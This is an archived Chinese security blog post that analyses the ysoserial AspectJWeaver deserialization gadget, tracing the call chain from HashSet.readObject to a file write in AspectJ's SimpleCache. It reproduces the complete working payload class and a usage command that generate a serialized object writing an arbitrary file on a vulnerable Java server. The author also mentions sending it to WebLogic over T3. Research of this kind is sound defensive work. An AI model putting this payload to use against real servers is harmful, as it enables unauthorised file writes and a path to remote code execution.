---
title: ysoserial AspectJWeaver file write gadget | Y4er
author: Y4er
blog_name: Y4er's Blog
blog_url: https://y4er.com/
source_url: https://y4er.com/posts/ysoserial-aspectjweaver-gadget
published_at: '2021-02-21'
archived_at: '2026-12-29'
category: 01-web-security
tags:
- ysoserial
- 反序列化
summary: 昨天在挖weblogic漏洞时发现ysoserial更新了一个新的gadget AspectJWeaver，今天分析一下。
license: 版权归原作者所有
content_hash: sha256:ac305537f2cc9dce5647cb7c80f58b0812413f09276927e826519bdae8f9a942
---

> **原文标题**：ysoserial AspectJWeaver file write gadget | Y4er
> **作者 / 博客**：Y4er（[Y4er's Blog](https://y4er.com/)）
> **原文链接**：<https://y4er.com/posts/ysoserial-aspectjweaver-gadget>
> **发布日期**：2021-02-21 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

[← 全部文章](/posts/)

[代码审计](/categories/%E4%BB%A3%E7%A0%81%E5%AE%A1%E8%AE%A1/)

# ysoserial AspectJWeaver file write gadget

昨天在挖weblogic漏洞时发现ysoserial更新了一个新的gadget AspectJWeaver，今天分析一下。

Y4er2021年2月21日3 分钟阅读

[#ysoserial](/tags/ysoserial/)[#反序列化](/tags/%E5%8F%8D%E5%BA%8F%E5%88%97%E5%8C%96/)

文章目录

[分析](#分析)[参考](#参考)

昨天在挖weblogic漏洞时发现ysoserial更新了一个新的gadget AspectJWeaver，今天分析一下。

## 分析

先看下yso给出的payload

```java
package ysoserial.payloads;

import org.apache.commons.codec.binary.Base64;
import org.apache.commons.collections.Transformer;
import org.apache.commons.collections.functors.ConstantTransformer;
import org.apache.commons.collections.keyvalue.TiedMapEntry;
import org.apache.commons.collections.map.LazyMap;
import ysoserial.payloads.annotation.Authors;
import ysoserial.payloads.annotation.Dependencies;
import ysoserial.payloads.annotation.PayloadTest;
import ysoserial.payloads.util.PayloadRunner;
import ysoserial.payloads.util.Reflections;

import java.io.Serializable;
import java.lang.reflect.Constructor;
import java.lang.reflect.Field;
import java.util.HashMap;
import java.util.HashSet;
import java.util.Map;

/*
Gadget chain:
HashSet.readObject()
    HashMap.put()
        HashMap.hash()
            TiedMapEntry.hashCode()
                TiedMapEntry.getValue()
                    LazyMap.get()
                        SimpleCache$StorableCachingMap.put()
                            SimpleCache$StorableCachingMap.writeToPath()
                                FileOutputStream.write()

Usage:
args = "<filename>;<base64 content>"
Example:
java -jar ysoserial.jar AspectJWeaver "ahi.txt;YWhpaGloaQ=="

More information:
https://medium.com/nightst0rm/t%C3%B4i-%C4%91%C3%A3-chi%E1%BA%BFm-quy%E1%BB%81n-%C4%91i%E1%BB%81u-khi%E1%BB%83n-c%E1%BB%A7a-r%E1%BA%A5t-nhi%E1%BB%81u-trang-web-nh%C6%B0-th%E1%BA%BF-n%C3%A0o-61efdf4a03f5
 */
@PayloadTest(skip="non RCE")
@SuppressWarnings({"rawtypes", "unchecked"})
@Dependencies({"org.aspectj:aspectjweaver:1.9.2", "commons-collections:commons-collections:3.2.2"})
@Authors({ Authors.JANG })

public class AspectJWeaver implements ObjectPayload<Serializable> {

    public Serializable getObject(final String command) throws Exception {
        int sep = command.lastIndexOf(';');
        if ( sep < 0 ) {
            throw new IllegalArgumentException("Command format is: <filename>:<base64 Object>");
        }
        String[] parts = command.split(";");
        String filename = parts[0];
        byte[] content = Base64.decodeBase64(parts[1]);

        Constructor ctor = Reflections.getFirstCtor("org.aspectj.weaver.tools.cache.SimpleCache$StoreableCachingMap");
        Object simpleCache = ctor.newInstance(".", 12);
        Transformer ct = new ConstantTransformer(content);
        Map lazyMap = LazyMap.decorate((Map)simpleCache, ct);
        TiedMapEntry entry = new TiedMapEntry(lazyMap, filename);
        HashSet map = new HashSet(1);
        map.add("foo");
        Field f = null;
        try {
            f = HashSet.class.getDeclaredField("map");
        } catch (NoSuchFieldException e) {
            f = HashSet.class.getDeclaredField("backingMap");
        }

        Reflections.setAccessible(f);
        HashMap innimpl = (HashMap) f.get(map);

        Field f2 = null;
        try {
            f2 = HashMap.class.getDeclaredField("table");
        } catch (NoSuchFieldException e) {
            f2 = HashMap.class.getDeclaredField("elementData");
        }

        Reflections.setAccessible(f2);
        Object[] array = (Object[]) f2.get(innimpl);

        Object node = array[0];
        if(node == null){
            node = array[1];
        }

        Field keyField = null;
        try{
            keyField = node.getClass().getDeclaredField("key");
        }catch(Exception e){
            keyField = Class.forName("java.util.MapEntry").getDeclaredField("key");
        }

        Reflections.setAccessible(keyField);
        keyField.set(node, entry);

        return map;

    }

    public static void main(String[] args) throws Exception {
        args = new String[]{"ahi.txt;YWhpaGloaQ=="};
        PayloadRunner.run(AspectJWeaver.class, args);
    }
}
```

先看堆栈后半段

`org.aspectj.weaver.tools.cache.SimpleCache.StoreableCachingMap#writeToPath`

![image.png](./images/01.webp)

writeToPath中key和value分别是文件名和内容。

`org.aspectj.weaver.tools.cache.SimpleCache.StoreableCachingMap#put`中调用了writeToPath。

![image.png](./images/02.webp)

现在如果反序列化时可以触发put方法，就可以自动写入文件。

再通过正向思维看前半段，我们的目的是寻找put方法调用。

在HashSet类的readObject中

![image.png](./images/03.webp)

进行了map.put，跟进

![image.png](./images/04.webp)

跟进hash()

![image.png](./images/05.webp)

这里自动调用了key.hashCode()即`org.apache.commons.collections.keyvalue.TiedMapEntry#hashCode`

![image.png](./images/06.webp)

hashCode()自动调用了getValue()

![image.png](./images/07.webp)

getValue()又调用自身map字段的get方法。自身map字段为Map类型，而在`org.apache.commons.collections.map.LazyMap#get`中进行了put方法，接上了我们后半段的put方法。

![image.png](./images/08.webp)

到此整条链就结束了，算是比较简单的一条gadget。

这条链我通过T3打过去，发现weblogic已经过滤了`org.apache.commons.collections.functors`包名，相信不久就会出现新的绕过。

![image.png](./images/09.webp)

## 参考

1. [我在weblogic服务器12.2.1.3.0中找到了一个新的RCE gadget](https://medium.com/nightst0rm/t%C3%B4i-%C4%91%C3%A3-chi%E1%BA%BFm-quy%E1%BB%81n-%C4%91i%E1%BB%81u-khi%E1%BB%83n-c%E1%BB%A7a-r%E1%BA%A5t-nhi%E1%BB%81u-trang-web-nh%C6%B0-th%E1%BA%BF-n%C3%A0o-61efdf4a03f5)

**文笔垃圾，措辞轻浮，内容浅显，操作生疏。不足之处欢迎大师傅们指点和纠正，感激不尽。**

[← 上一篇**使用C#进行直接系统调用syscall**](/posts/using-csharp-to-syscall/)

[下一篇 →**WebLogic CVE-2020-14756 T3/IIOP 反序列化RCE**](/posts/weblogic-cve-2020-14756/)

Continue reading

## 相关文章

[代码审计](/categories/%E4%BB%A3%E7%A0%81%E5%AE%A1%E8%AE%A1/)2020年6月10日4 分钟阅读

## [Ysoserial JDK7u21](/posts/ysoserial-jdk7u21/)

getTransletInstance()中将恶意字节码加载进来并且new实例，在实例化时rce。

[#ysoserial](/tags/ysoserial/)[#反序列化](/tags/%E5%8F%8D%E5%BA%8F%E5%88%97%E5%8C%96/)[#Java](/tags/Java/)

[→](/posts/ysoserial-jdk7u21/)

[代码审计](/categories/%E4%BB%A3%E7%A0%81%E5%AE%A1%E8%AE%A1/)2020年2月16日2 分钟阅读

## [Apache Dubbo CVE-2019-17564 反序列化分析](/posts/apache-dubbo-cve-2019-17564/)

漏洞描述 Apache Dubbo支持多种协议,官方推荐使用Dubbo协议。

[#反序列化](/tags/%E5%8F%8D%E5%BA%8F%E5%88%97%E5%8C%96/)[#Dubbo](/tags/Dubbo/)[#CVE](/tags/CVE/)[#ysoserial](/tags/ysoserial/)

[→](/posts/apache-dubbo-cve-2019-17564/)

[代码审计](/categories/%E4%BB%A3%E7%A0%81%E5%AE%A1%E8%AE%A1/)2020年2月15日8 分钟阅读

## [Java RMI原理及反序列化学习](/posts/java-rmi/)

RMI简介 Java远程方法调用，即Java RMI（Java Remote Method Invocation）是Java编程语言里，一种用于实现远程过程调用的应用程序编程接口。它使客户机上运行的程序可以调用远程服务器上的对象。远程方法调用特性使Java编程人员能够在网络环境中分布操作。

[#Java](/tags/Java/)[#RMI](/tags/RMI/)[#反序列化](/tags/%E5%8F%8D%E5%BA%8F%E5%88%97%E5%8C%96/)[#ysoserial](/tags/ysoserial/)

[→](/posts/java-rmi/)
